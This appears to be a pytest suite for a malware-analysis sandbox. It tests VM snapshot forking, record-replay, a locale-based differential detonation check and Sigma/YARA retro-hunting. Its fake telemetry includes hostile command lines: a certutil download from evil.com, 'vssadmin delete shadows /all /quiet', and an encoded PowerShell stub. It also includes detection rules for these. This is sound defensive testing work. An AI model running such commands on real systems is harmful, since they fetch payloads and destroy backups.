"""Phase 23 (Milestone v2.0) Mid-Run Forking, Differential Detonation Matrix, & Retro-Hunting Tests."""

from __future__ import annotations

import json
import shutil
import tempfile
import time
from pathlib import Path
from typing import Any

import pytest
from fastapi.testclient import TestClient

from app.analysis.differential import (
    DifferentialAnalyzer,
    DifferentialReport,
    EvasionHeuristicAlert,
)
from app.analysis.retro_hunter import RetroHunter, RetroHuntResult
from app.core.config import settings
from app.db.vault import ThreatVault, VaultEntry
from app.hypervisor.models import ForkOptions, OSProfile, SessionConfig
from app.hypervisor.overlay import create_child_fork_overlay, create_cow_overlay
from app.hypervisor.qemu_replay import QemuRecordReplayConfig
from app.hypervisor.session_manager import HypervisorSession, SessionManager
from app.main import app


@pytest.fixture
def client() -> TestClient:
    return TestClient(app)


@pytest.fixture
def temp_workspace() -> Path:
    tmp = Path(tempfile.mkdtemp(prefix="openware_p23_test_"))
    yield tmp
    ThreatVault.reset_instance()
    shutil.rmtree(tmp, ignore_errors=True)


def test_qcow2_child_fork_overlay_chaining(temp_workspace: Path):
    """Test create_child_fork_overlay builds a COW child chained to parent."""
    # Create fake base and parent overlay
    base_img = temp_workspace / "base.qcow2"
    parent_overlay = temp_workspace / "parent_overlay.qcow2"
    child_overlay = temp_workspace / "child_fork.qcow2"

    # Use qemu-img to create valid base
    import subprocess
    subprocess.run(["qemu-img", "create", "-f", "qcow2", str(base_img.resolve()), "10M"], check=True)

    # Create parent overlay
    create_cow_overlay(base_img, parent_overlay)
    assert parent_overlay.exists()

    # Create child fork overlay chained to parent
    res_path, elapsed_ms = create_child_fork_overlay(parent_overlay, child_overlay)
    assert res_path.exists()
    assert elapsed_ms >= 0.0

    # Inspect backing file of child overlay via qemu-img info
    info_proc = subprocess.run(
        ["qemu-img", "info", str(child_overlay.resolve())],
        stdout=subprocess.PIPE,
        text=True,
        check=True,
    )
    assert "parent_overlay.qcow2" in info_proc.stdout


def test_qemu_record_replay_config():
    """Test deterministic QEMU -icount rr flag generation and TCG enforcement."""
    rr_file = Path("/tmp/replay_test.bin")
    rr_rec = QemuRecordReplayConfig("record", rr_file)
    assert rr_rec.is_active() is True
    assert rr_rec.is_tcg_enforced() is True

    rec_args = rr_rec.build_qemu_args()
    assert "-icount" in rec_args
    assert "rr=record" in rec_args[1]

    # Replay mode
    rr_rep = QemuRecordReplayConfig("replay", rr_file)
    rep_args = rr_rep.build_qemu_args()
    assert "rr=replay" in rep_args[1]

    # Disabled mode
    rr_dis = QemuRecordReplayConfig("disabled")
    assert rr_dis.is_active() is False
    assert rr_dis.build_qemu_args() == []

    # Enforce TCG: strips -enable-kvm and replaces host cpu
    raw_args = ["qemu-system-x86_64", "-enable-kvm", "-cpu", "host,kvm=off", "-m", "2048"]
    tcg_args = QemuRecordReplayConfig.enforce_tcg_args(raw_args)
    assert "-enable-kvm" not in tcg_args
    assert "-cpu" in tcg_args
    assert "qemu64" in tcg_args


@pytest.mark.asyncio
async def test_session_manager_midrun_forking(temp_workspace: Path):
    """Test forking a session inherits telemetry, creates branch metadata, and indexes in ThreatVault."""
    db_file = temp_workspace / "vault.db"
    vault = ThreatVault.get_instance(db_path=db_file)
    sessions_dir = temp_workspace / "sessions"
    sessions_dir.mkdir(parents=True, exist_ok=True)

    mgr = SessionManager(sessions_dir=sessions_dir)
    parent_cfg = SessionConfig(
        session_id="sess_parent_001",
        timeout_sec=120,
        os_profile=OSProfile.LINUX_ALPINE,
        custom_sessions_dir=sessions_dir,
    )
    parent = await mgr.create_session(parent_cfg)
    parent.sample_name = "test_malware.elf"

    # Add dummy historical telemetry
    from app.telemetry.models import ActorInfo, EventTarget, GuestEvent
    parent.events_history.append(
        GuestEvent(
            session_id="sess_parent_001",
            seq=1,
            timestamp_ns=1000,
            relative_sec=1.2,
            category="process",
            action="execve",
            actor=ActorInfo(pid=100, exe="/tmp/sample.elf", cmdline="./sample.elf"),
            target=EventTarget(type="process", path="/tmp/sample.elf"),
            tags=["execution"],
            severity="suspicious",
            source="traced",
        )
    )

    # Fork session
    options = ForkOptions(
        branch_name="time_jump_30d",
        time_shift_sec=3600,
        description="Fast-forwarded 1 hour to test sleep evasion",
    )
    child = await mgr.fork_session("sess_parent_001", options)

    assert child.parent_session_id == "sess_parent_001"
    assert "time_jump_30d" in child.session_id
    assert child.fork_metadata is not None
    assert child.fork_metadata.branch_name == "time_jump_30d"
    assert len(child.events_history) == 1
    assert child.events_history[0].actor.pid == 100

    # Verify retrieval of forks
    forks = mgr.get_session_forks("sess_parent_001")
    assert len(forks) >= 1
    assert forks[0]["child_session_id"] == child.session_id


def test_differential_detonation_geofencing_alert(temp_workspace: Path):
    """Test DifferentialAnalyzer flags Anti-CIS Geofencing evasion between US and CIS profiles."""
    db_file = temp_workspace / "vault.db"
    vault = ThreatVault.get_instance(db_path=db_file)

    # Session A: Windows 10 US Locale (Full malicious detonation)
    bundle_a = {
        "events": [
            {
                "seq": 1,
                "category": "process",
                "action": "execve",
                "actor": {"pid": 1000, "exe": "malware.exe", "cmdline": "malware.exe"},
            },
            {
                "seq": 2,
                "category": "process",
                "action": "spawn",
                "actor": {"pid": 1000, "exe": "powershell.exe", "cmdline": "powershell.exe -enc AAAA"},
            },
            {
                "seq": 3,
                "category": "process",
                "action": "spawn",
                "actor": {"pid": 2000, "exe": "vssadmin.exe", "cmdline": "vssadmin delete shadows"},
            },
            {
                "seq": 4,
                "category": "process",
                "action": "spawn",
                "actor": {"pid": 3000, "exe": "certutil.exe", "cmdline": "certutil -urlcache -f http://evil.com/payload.bin"},
            },
        ],
        "network_sinks": [
            {"request": "evil.com:80", "type": "http", "bytes": 10240},
        ],
        "dropped_files": [{"path": "C:\\mal.exe", "sha256": "abc"}],
        "profile_details": {"locale": "en-US", "privilege": "admin"},
    }
    entry_a = VaultEntry(
        session_id="sess_us_det",
        created_at=time.time(),
        created_at_iso="2026-11-14T10:00:00Z",
        sample_name="ransomware_sample.exe",
        sample_sha256="aaabbbccc111",
        os_profile="windows_10_us",
        verdict_score=95,
        verdict_severity="MALICIOUS",
        full_bundle=bundle_a,
    )
    vault.archive_entry(entry_a)

    # Session B: Windows 10 CIS Locale (Immediate self-termination upon 0x0419 check)
    bundle_b = {
        "events": [
            {
                "seq": 1,
                "category": "registry",
                "action": "reg_query",
                "actor": {"pid": 1000, "exe": "malware.exe", "cmdline": "malware.exe"},
                "target": {"path": "HKCU\\Keyboard Layout\\Preload", "details": {"value": "0x0419"}},
            },
        ],
        "network_sinks": [],
        "dropped_files": [],
        "profile_details": {"locale": "ru-RU", "privilege": "admin"},
    }
    entry_b = VaultEntry(
        session_id="sess_cis_det",
        created_at=time.time(),
        created_at_iso="2026-11-14T10:05:00Z",
        sample_name="ransomware_sample.exe",
        sample_sha256="aaabbbccc111",
        os_profile="windows_10_cis",
        verdict_score=10,
        verdict_severity="CLEAN",
        full_bundle=bundle_b,
    )
    vault.archive_entry(entry_b)

    report = DifferentialAnalyzer.compare_sessions("sess_us_det", "sess_cis_det", vault=vault)
    assert report.score_delta == 85
    assert len(report.evasion_alerts) >= 1

    geo_alert = next((a for a in report.evasion_alerts if a.category == "geofencing"), None)
    assert geo_alert is not None
    assert geo_alert.severity == "critical"
    assert "Anti-CIS" in geo_alert.title

    # Verify process diff identifies unique processes
    unique_a = [p for p in report.process_diff if p.diff_status == "unique_a"]
    assert any("powershell" in p.name.lower() for p in unique_a)
    assert any("vssadmin" in p.name.lower() for p in unique_a)


def test_retro_hunter_sigma_vault_scan(temp_workspace: Path):
    """Test RetroHunter parses ad-hoc Sigma YAML rule and matches historical vault sessions in <2.0s."""
    db_file = temp_workspace / "vault.db"
    vault = ThreatVault.get_instance(db_path=db_file)

    # Ingest 10 historical sessions, 2 of which contain Volume Shadow Copy Deletion
    for i in range(10):
        is_target = (i in (2, 7))
        events = [
            {
                "seq": 1,
                "category": "process",
                "action": "execve",
                "actor": {
                    "pid": 7200 + i,
                    "exe": "vssadmin.exe" if is_target else "notepad.exe",
                    "cmdline": "vssadmin.exe delete shadows /all /quiet" if is_target else "notepad.exe readme.txt",
                },
            }
        ]
        entry = VaultEntry(
            session_id=f"sess_hunt_test_{i}",
            created_at=time.time(),
            created_at_iso=f"2026-11-14T10:{i:02d}:00Z",
            sample_name="sample_target.exe" if is_target else "benign.exe",
            sample_sha256=f"hash_{i}",
            os_profile="windows_10",
            verdict_score=90 if is_target else 5,
            verdict_severity="MALICIOUS" if is_target else "CLEAN",
            full_bundle={"events": events, "network_sinks": []},
        )
        vault.archive_entry(entry)

    rule_yaml = """
title: Volume Shadow Copy Deletion via VSSAdmin
id: retro_vssadmin_01
status: experimental
level: high
logsource:
    category: process_creation
detection:
    selection:
        Image|endswith: 'vssadmin.exe'
        CommandLine|contains:
            - 'delete'
            - 'shadows'
    condition: selection
"""
    result = RetroHunter.hunt_sigma(rule_yaml, limit_sessions=50, vault=vault)
    assert isinstance(result, RetroHuntResult)
    assert result.scanned_sessions_count == 10
    assert result.matched_sessions_count == 2
    assert result.execution_time_ms < 2000.0  # Must be sub-2-second

    matched_ids = {m.session_id for m in result.matches}
    assert "sess_hunt_test_2" in matched_ids
    assert "sess_hunt_test_7" in matched_ids

    # Check match snippet details
    m0 = result.matches[0]
    assert len(m0.matched_snippets) >= 1
    assert "vssadmin" in m0.matched_snippets[0]["cmdline"]


def test_retro_hunter_yara_scan(temp_workspace: Path):
    """Test RetroHunter compiles YARA rule and scans session directories."""
    db_file = temp_workspace / "vault.db"
    vault = ThreatVault.get_instance(db_path=db_file)
    sessions_dir = Path(settings.SESSIONS_DIR)

    target_sess = "sess_yara_target_01"
    target_dir = sessions_dir / target_sess
    target_dir.mkdir(parents=True, exist_ok=True)
    try:
        sample_file = target_dir / "sample.bin"
        sample_file.write_bytes(b"MZ\x90\x00SPECIAL_COBALT_STRIKE_MAGIC_BEACON_FLAG_1234\x00")

        entry = VaultEntry(
            session_id=target_sess,
            created_at=time.time(),
            created_at_iso="2026-11-14T10:00:00Z",
            sample_name="beacon.exe",
            sample_sha256="1234567890abcdef",
            os_profile="windows_10",
            verdict_score=100,
            verdict_severity="MALICIOUS",
            full_bundle={"events": []},
        )
        vault.archive_entry(entry)

        yara_rule = """
rule CobaltStrike_Magic_Beacon {
    strings:
        $magic = "SPECIAL_COBALT_STRIKE_MAGIC_BEACON_FLAG"
    condition:
        $magic
}
"""
        result = RetroHunter.hunt_yara(yara_rule, limit_sessions=50, vault=vault)
        assert result.matched_sessions_count >= 1
        assert any(m.session_id == target_sess for m in result.matches)
    finally:
        shutil.rmtree(target_dir, ignore_errors=True)


def test_api_fork_and_differential_endpoints(client: TestClient, temp_workspace: Path):
    """Test FastAPI REST endpoints for forking, differential detonate, and retro-hunting."""
    # 1. Retro hunt API endpoint
    sigma_yaml = """
title: Test Cmdline Discovery
id: test_cmdline_01
level: medium
logsource:
    category: process_creation
detection:
    selection:
        CommandLine|contains: 'whoami'
    condition: selection
"""
    res = client.post("/api/v1/vault/retro_hunt", json={
        "rule_type": "sigma",
        "rule_content": sigma_yaml,
        "max_sessions": 20,
    })
    assert res.status_code == 200
    data = res.json()
    assert "hunt_id" in data
    assert "execution_time_ms" in data

    # 2. Retro hunt history endpoint
    hist_res = client.get("/api/v1/vault/retro_hunt/history")
    assert hist_res.status_code == 200
    hist_data = hist_res.json()
    assert "history" in hist_data
    assert hist_data["count"] >= 1

    # 3. Differential analysis API endpoint
    diff_res = client.post("/api/v1/analysis/differential", json={
        "session_a_id": "sess_nonexistent_a",
        "session_b_id": "sess_nonexistent_b",
    })
    assert diff_res.status_code == 200
    diff_data = diff_res.json()
    assert "score_delta" in diff_data
    assert "process_diff" in diff_data
    assert "network_diff" in diff_data
